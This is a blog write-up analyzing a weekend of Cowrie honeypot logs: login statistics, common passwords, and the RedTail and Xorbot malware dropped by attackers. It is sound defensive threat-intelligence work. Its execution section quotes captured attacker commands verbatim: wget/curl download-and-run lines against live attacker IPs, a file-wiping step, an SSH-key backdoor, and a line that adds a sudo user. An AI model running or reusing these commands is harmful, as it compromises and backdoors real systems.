---
title: "Weekend Plan: Cowrie Honeypot Log Analysis"
description: "Analysis of Cowrie honeypot logs collected over a weekend"
date: 2024-12-20
tags:
  - Honeypot
externalUrl: "https://medium.com/@pedrinazzim/weekend-plan-cowrie-honeypot-log-analysis-afd707f801f6"
---

Deploying an honeypot has been something that I’ve been wanting to do for a while and finally this weekend I had some time to deploy one and to analyze its results. I deployed a Cowrie instance with Docker on a server exposed to the Internet on Friday December 13th at around 7pm and stopped it on Sunday December 15h in the morning. I did not publish the IP address of the server anywhere but overall the honeypot logged 8104 events and I created a Jupyter notebook (available [here](<https://github.com/marcopedrinazzi/cowrie-honeypot-log-analysis>)) to simplify the analysis of the logs in case the honeypot is not configured to send data to an ELK-stack, Splunk, etc.

But, what is Cowrie? [Cowrie](<http://github.com/cowrie/cowrie/>) is a medium to high interaction SSH and Telnet honeypot designed to log brute force attacks and the shell interaction performed by the attacker. In medium interaction mode (shell) it emulates a UNIX system in Python, in high interaction mode (proxy) it functions as an SSH and telnet proxy to observe attacker behavior to another system. Cowrie is maintained by [Michel Oosterhof](<https://github.com/micheloosterhof>).

I’ll structure the analysis in two macro categories: Sessions &amp; Logins and Execution.

## Sessions &amp; Logins

123 unique public IPs were found in the dataset. 1558 sessions were detected. The 10 source IPs with the most sessions are the following.

The 10 source IPs with the most sessions

| src_ip | count |
| :--- | ---: |
| 87.120.127.241 | 571 |
| 176.109.92.170 | 248 |
| 83.222.191.62 | 100 |
| 37.44.238.68 | 95 |
| 2.57.122.195 | 65 |
| 139.59.208.44 | 61 |
| 178.160.195.60 | 47 |
| 195.178.110.67 | 36 |
| 159.89.181.166 | 35 |
| 60.191.20.210 | 31 |

The IP 87.120.127\[.\]241 is located in the [Netherlands](<https://www.abuseipdb.com/check/87.120.127.241>), the IP 176.109.92\[.\]170 is located in [Russia](<https://www.abuseipdb.com/check/176.109.92.170>) and the IP 83.222.191\[.\]62 is located in [Bulgaria](<https://www.abuseipdb.com/check/83.222.191.62>).

The IP map report shows that the honeypot received connections from (almost) every part of the world:

<figure>
<a href="/img/weekend-plan-cowrie-honeypot-log-analysis/02.webp"><img eleventy:ignore src="/img/weekend-plan-cowrie-honeypot-log-analysis/02.webp" alt="World map of source IPs recorded by Cowrie." width="1549" height="796" loading="lazy" decoding="async"></a>
<figcaption>IP Map Report (geneated with IPInfo API and Folium)</figcaption>
</figure>

Overall the honeypot logged 1387 login events (248 succeeded, 1139 failed).

### Logins succeeded

The 10 source IPs with the highest number of login attempts that succeeded are the following.

The 10 source IPs with the highest number of login attempts that succeeded

| src_ip | count |
| :--- | ---: |
| 87.120.127.241 | 91 |
| 176.109.92.170 | 60 |
| 37.44.238.68 | 18 |
| 178.160.195.60 | 10 |
| 87.120.113.231 | 7 |
| 45.148.10.203 | 6 |
| 46.19.143.66 | 5 |
| 195.178.110.67 | 4 |
| 2.57.122.194 | 3 |
| 94.103.125.7 | 3 |

At the time of writing, all the IPs are well-known on VirusTotal, their detection score ranges from 5/94 (87.120.127\[.\]241, 94.103.125\[.\]7) to 20/94 (37.44.238\[.\]68).

The honeypot was configured to accept login to user `root` using any password (even empty). The 10 most frequent password used by threat actors are shown below.

The 10 most frequent password used by threat actors

| password | count |
| :--- | ---: |
| | 14 |
| admin | 10 |
| ubnt | 8 |
| password | 6 |
| 0 | 6 |
| kjashd123sadhj123dhs1SS | 5 |
| toor | 4 |
| ftpuser | 4 |
| 12345678 | 4 |
| ------fuck------ | 4 |

### Logins failed

The 10 source IPs with the highest number of login attempts that failed are the following.

The 10 source IPs with the highest number of login attempts that failed

| src_ip | count |
| :--- | ---: |
| 87.120.127.241 | 479 |
| 176.109.92.170 | 187 |
| 83.222.191.62 | 100 |
| 37.44.238.68 | 77 |
| 2.57.122.195 | 62 |
| 139.59.208.44 | 59 |
| 178.160.195.60 | 36 |
| 159.89.181.166 | 34 |
| 195.178.110.67 | 31 |
| 2.57.122.194 | 27 |

At the time of writing, all the IPs are well-known on VirusTotal and their detection score ranges from 10/94 (2.57.122\[.\]195) to 15/94 (178.160.195\[.\]60).

The 10 most frequent usernames and passwords used by threat actors in failed login attemps are shown below.

The 10 most frequent usernames used by threat actors in failed login attemps

| username | count |
| :--- | ---: |
| admin | 33 |
| ubuntu | 30 |
| ftpuser | 30 |
| oracle | 21 |
| debian | 21 |
| steam | 17 |
| test | 16 |
| ubnt | 15 |
| postgres | 14 |
| solana | 14 |

The 10 most frequent passwords used by threat actors in failed login attemps

| password | count |
| :--- | ---: |
| 123456 | 166 |
| 123 | 45 |
| password | 23 |
| admin | 19 |
| 1 | 19 |
| ftpuser | 16 |
| 12345678 | 16 |
| root | 13 |
| ubnt | 11 |
| 111111 | 10 |

## Execution

The goal of this section is to identify the attack patterns used by threat actors and logged by the honeypot.

### RedTail cryptocurrency mining malware

The threat actors uploaded 9 files with SFTP. The IP 87.120.113.231 uploaded the same 7 files 6 times for a total of 42 uploads.

The overview of the files uploaded is the shown below.

Overview of the files uploaded

| | shasum | src_ip | filename | count |
| ---: | :--- | :--- | :--- | ---: |
| 0 | `29f8524562c2436f42019e0fc473bd88584234c57979c7375c1ace3648784e4b` | 87.120.113.231 | redtail.x86_64 | 7 |
| 1 | `3b15778595cef00d1a51035dd4fd65e6be97e73544cb1899f40aec4aaa0445ae` | 87.120.113.231 | setup.sh | 7 |
| 2 | `69dc9dd8065692ea262850b617c621e6c1361e9095a90b653b26e3901597f586` | 87.120.113.231 | redtail.i686 | 7 |
| 3 | `992cb5a753697ee2642aa390f09326fcdb7fd59119053d6b1bdd35d47e62f472` | 87.120.113.231 | redtail.arm8 | 7 |
| 4 | `d4635f0f5ab84af5e5194453dbf60eaebf6ec47d3675cb5044e5746fb48bd4b4` | 87.120.113.231 | redtail.arm7 | 7 |
| 5 | `d46555af1173d22f07c37ef9c1e0e74fd68db022f2b6fb3ab5388d2c5bc6a98e` | 87.120.113.231 | clean.sh | 7 |

`redtail.x86_64`, `setup.sh`, `clean.sh`, `redtail.i686`, `redtail.arm8`, `redtail.arm7` are all part of RedTail cryptocurrency mining malware. [Guy Bruneau](<https://x.com/guybruneau>) did a great analysis on it that you can read [here](<https://isc.sans.edu/diary/30950>).

The command sequence used to launch the malware

```
chmod +x clean.sh; sh clean.sh; rm -rf clean.sh; chmod +x setup.sh; sh setup.sh; rm -rf setup.sh; mkdir -p ~/.ssh; chattr -ia ~/.ssh/authorized_keys; echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCqHrvnL6l7rT/mt1AdgdY9tC1GPK216q0q/7neNVqm7AgvfJIM3ZKniGC3S5x6KOEApk+83GM4IKjCPfq007SvT07qh9AscVxegv66I5yuZTEaDAG6cPXxg3/0oXHTOTvxelgbRrMzfU5SEDAEi8+ByKMefE+pDVALgSTBYhol96hu1GthAMtPAFahqxrvaRR4nL4ijxOsmSLREoAb1lxiX7yvoYLT45/1c5dJdrJrQ60uKyieQ6FieWpO2xF6tzfdmHbiVdSmdw0BiCRwe+fuknZYQxIC1owAj2p5bc+nzVTi3mtBEk9rGpgBnJ1hcEUslEf/zevIcX8+6H7kUMRr rsa-key-20230629" > ~/.ssh/authorized_keys; chattr +ai ~/.ssh/authorized_keys; uname -a; echo -e "\x61\x75\x74\x68\x5F\x6F\x6B\x0A"
```

In this sequence of commands the threat actor:

- Runs two scripts, `clean.sh` and `setup.sh`, after making them executable, then deletes them.
- Ensures the `~/.ssh` directory exists and modifies the SSH `authorized_keys` file by removing the protection flags, making the file writable and modifiable.
- Adds a new SSH public key.
- Re-applies protection flags to make the file immutable and append-only again.
- Prints system information using `uname -a`.
- Prints a confirmation message `auth_ok` to indicate successful execution.

<figure>
<a href="/img/weekend-plan-cowrie-honeypot-log-analysis/09.webp"><img eleventy:ignore src="/img/weekend-plan-cowrie-honeypot-log-analysis/09.webp" alt="Screenshot of the clean.sh script found in the upload." width="880" height="480" loading="lazy" decoding="async"></a>
<figcaption>clean.sh</figcaption>
</figure>

As expected, `clean.sh` is well-known on VirusTotal and has a detection score of 19/57. The script performs the following actions:

1. Disables and stops a service named `c3pool_miner`

2\. Iterates through user and system crontabs, as well as cron directories and removes any crontab entries containing the following commands: `wget`, `curl`, `/dev/tcp`, `.sh`, `nc`, and `base64 -d` . This commands are related to downloading files, executing commands, or establishing network connections and are typically abused by threat actors in their attacks.

3\. Cleans up temporary directories by removing all files within `/tmp` , `/var/tmp `and `/dev/shm`

(Credits to [VirusTotal Code Insights](<https://www.virustotal.com/gui/file/d46555af1173d22f07c37ef9c1e0e74fd68db022f2b6fb3ab5388d2c5bc6a98e>) for the initial analysis, that saved me some minutes trying to find the best way to explain the code of the script 😆)

<figure>
<a href="/img/weekend-plan-cowrie-honeypot-log-analysis/10.webp"><img eleventy:ignore src="/img/weekend-plan-cowrie-honeypot-log-analysis/10.webp" alt="Screenshot of the setup.sh script found in the upload." width="1202" height="782" loading="lazy" decoding="async"></a>
<figcaption>setup.sh</figcaption>
</figure>

Meanwhile, `setup.sh` has a score of 25/61 on Virus Total. The functioning of the script is explained as follows.

1\. The script starts by determining the system architecture (`ARCH`) based on the output of the `uname -mp`command. It checks for various common architectures such as *x86_64*, *i686*, *armv8*, *armv7*, and sets the `ARCH `variable accordingly. If none of these architectures are detected, it sets the `NOARCH` variable to true. This helps the script know which version of the `redtail` binary to run later.

2\. It then identifies directories that are mounted with the `noexec` option using the `cat /proc/mounts | grep 'noexec' | awk '{print $2}'` command. These directories are excluded from the search for writable directories.

3\. The script uses the `find` command to search for directories that meet the following criteria:<br>
 — Owned by the current user<br>
 — Have read, write, and execute permissions for the user<br>
 — Not located in `/tmp` or `/proc`<br>
 — Not located in any of the `noexec` directories identified earlier.

The purpose of point 2 and 3 is to locate safe places to drop and execute malicious files without encountering permission issues.

4\. It iterates through the list of writable directories and `/tmp`, `/var/tmp`, and `/dev/shm`, and for each directory, it checks if it can create and write to a file named `.testfile` by using touch and it attemps to attempts to create and write a file of 2MB size using either `dd` or `truncate `called `.testfile2`. This checks if the directory allows file creation and has sufficient space. If the checks above are successful, it copies the `redtail.* `files from the current working directory into that directory.

5\. After copying the files, it attempts to execute the `.redtail` file with the argument `ssh` . The`.redtail` is created based on the detected architecture, if none is detected the script attemps to run the binary of every architecture (*x86_64*, *i686*, *armv8*, <em>armv7).</em>

6\. Finally, it removes all the RedTail related files

(Credits again to [VirusTotal Code insights](<https://www.virustotal.com/gui/file/3b15778595cef00d1a51035dd4fd65e6be97e73544cb1899f40aec4aaa0445ae>) for the initial analysis, that saved me again some minutes trying to find the best way to explain the code of the script 😆)

### More malwares! Xorbot

The honeypot logged several attemps to run the following two commands. The command structure is identical but the IP where the malicious scripts are hosted is different. In the first case, the IP address is 37.44.238\[.\]68 (20/94 on VT), in the second case it is 87.121.86\[.\]228 (10/94 on VT)

```
cd /tmp;rm -rf /tmp/* || cd /var/run || cd /mnt || cd /root;rm -rf /root/* || cd /; wget http://37.44.238.68/bins.sh; curl -O http://37.44.238.68/bins.sh;/bin/busybox wget http://37.44.238.68/bins.sh; chmod 777 bins.sh;./bins.sh;sh bins.sh; rm bins.sh
```

```
cd /tmp;rm -rf /tmp/* || cd /var/run || cd /mnt || cd /root;rm -rf /root/* || cd /; wget http://87.121.86.228/bins.sh; curl -O http://87.121.86.228/bins.sh;/bin/busybox wget http://87.121.86.228/bins.sh; chmod 777 bins.sh;./bins.sh;sh bins.sh; rm bins.sh
```

In this sequence of commands the threat actor:

1. Changes the current working directory to `/tmp`
1. Deletes all files and directories inside `/tmp`
1. If the previous command fails, it moves on to the next directory. Firstly, it tries to change to `/var/run` , if that fails to `/mnt` and lastly to `/root` .
1. If it successfully changes to `/root`, it deletes all files in the `/root` directory.
1. Retrieves `bins.sh` using `wget`, `curl`, or BusyBox as fallbacks.
1. Changes the permissions of `bins.sh` in order to give read, write and execute permissions for the owner, for the group and for the others (everyone).
1. Runs `bins.sh` using different methods to ensure success.
1. Deletes the script after execution to cover tracks.

This commands execution was always followed by the command `whoami`

Below the contents of the two `bins.sh` downloaded on the honeypot.

<figure>
<a href="/img/weekend-plan-cowrie-honeypot-log-analysis/11.webp"><img eleventy:ignore src="/img/weekend-plan-cowrie-honeypot-log-analysis/11.webp" alt="Terminal showing the first captured bins.sh file." width="1902" height="890" loading="lazy" decoding="async"></a>
<figcaption>bins.sh (1fa505863d5045330db30b33a7668683f28d6481ff899c782c1d9273d56766a2)</figcaption>
</figure>

<figure>
<a href="/img/weekend-plan-cowrie-honeypot-log-analysis/12.webp"><img eleventy:ignore src="/img/weekend-plan-cowrie-honeypot-log-analysis/12.webp" alt="Terminal showing the second captured bins.sh file." width="1912" height="886" loading="lazy" decoding="async"></a>
<figcaption>bins.sh (d1c5f8343f38273e6943502feb87d97ddbb19123fc3e6c0b891a1fb248ec4d30)</figcaption>
</figure>

Both files are associated with the XorBot family, as shown on Malware Bazaar. NSFOCUS did a great analysis on it that you can read [here](<https://nsfocusglobal.com/alert-xorbot-comes-back-with-enhanced-tactics/>). The `bins.sh` found on the honeypot match the pattern of Xorbot’s propagation script found in the article by NSFOCUS. Essentially, the `bins.sh` file downloads files from a remote server and executes them. Each downloaded binary is specific to a CPU architecture (e.g., `mipsel`, `armv7l`, `i586`, `x86_64`, etc.).

### Other commands: persistence and discovery

The honeypot logged 219 command executions that succeeded, `uname -s -v -n -r -m` was recorded as the most frequent command that was used (159 times). The uname command in Linux is used by threat actors to perform System Information **Discovery**. The usage `uname `with other flags was logged too, like in the example below.

<figure>
<a href="/img/weekend-plan-cowrie-honeypot-log-analysis/13.webp"><img eleventy:ignore src="/img/weekend-plan-cowrie-honeypot-log-analysis/13.webp" alt="Terminal output from the captured session." width="1418" height="142" loading="lazy" decoding="async"></a>
</figure>

In this scenario, the threat actor gathered system details (CPU, OS, and network information), checked for processes related to cryptocurrency miners and listed details information about files in the specified paths. I discovered in the [blog post](<https://malwaremily.medium.com/honeypot-logs-a-botnets-search-for-mikrotik-routers-48e69e110e52>) by malwaremilly that this activity is related to a botnet targeting Mikrotik Routers.

A simple sequence to obtain **persistence** was logged a few times.

```
apt update && apt install sudo curl -y && sudo useradd -m -p $(openssl passwd -1 qdDqWJCG) system && sudo usermod -aG sudo system
```

The threat actor added a user called `system` and later added it to the `sudo` to grant administrative privileges

## Conclusions

It was a fun weekend project, I’m excited to see the results that I can get by running the honeypot for a longer period of time and for sure I’ll try to use other honeypots too (like [Galah](<https://github.com/0x4D31/galah>) and [Belzebub](<https://github.com/mariocandela/beelzebub>)).

The Jupyter notebook I created is available on my GitHub:

[**GitHub - marcopedrinazzi/cowrie-honeypot-log-analysis: Jupyter Notebook to help you analyze Cowrie…**<br>
<em>Jupyter Notebook to help you analyze Cowrie honeypot logs. - GitHub - marcopedrinazzi/cowrie-honeypot-log-analysis…</em>github.com](<https://github.com/marcopedrinazzi/cowrie-honeypot-log-analysis>)

Any contribution, feedback, or idea is welcome.

[Read the original article](https://medium.com/@pedrinazzim/weekend-plan-cowrie-honeypot-log-analysis-afd707f801f6).
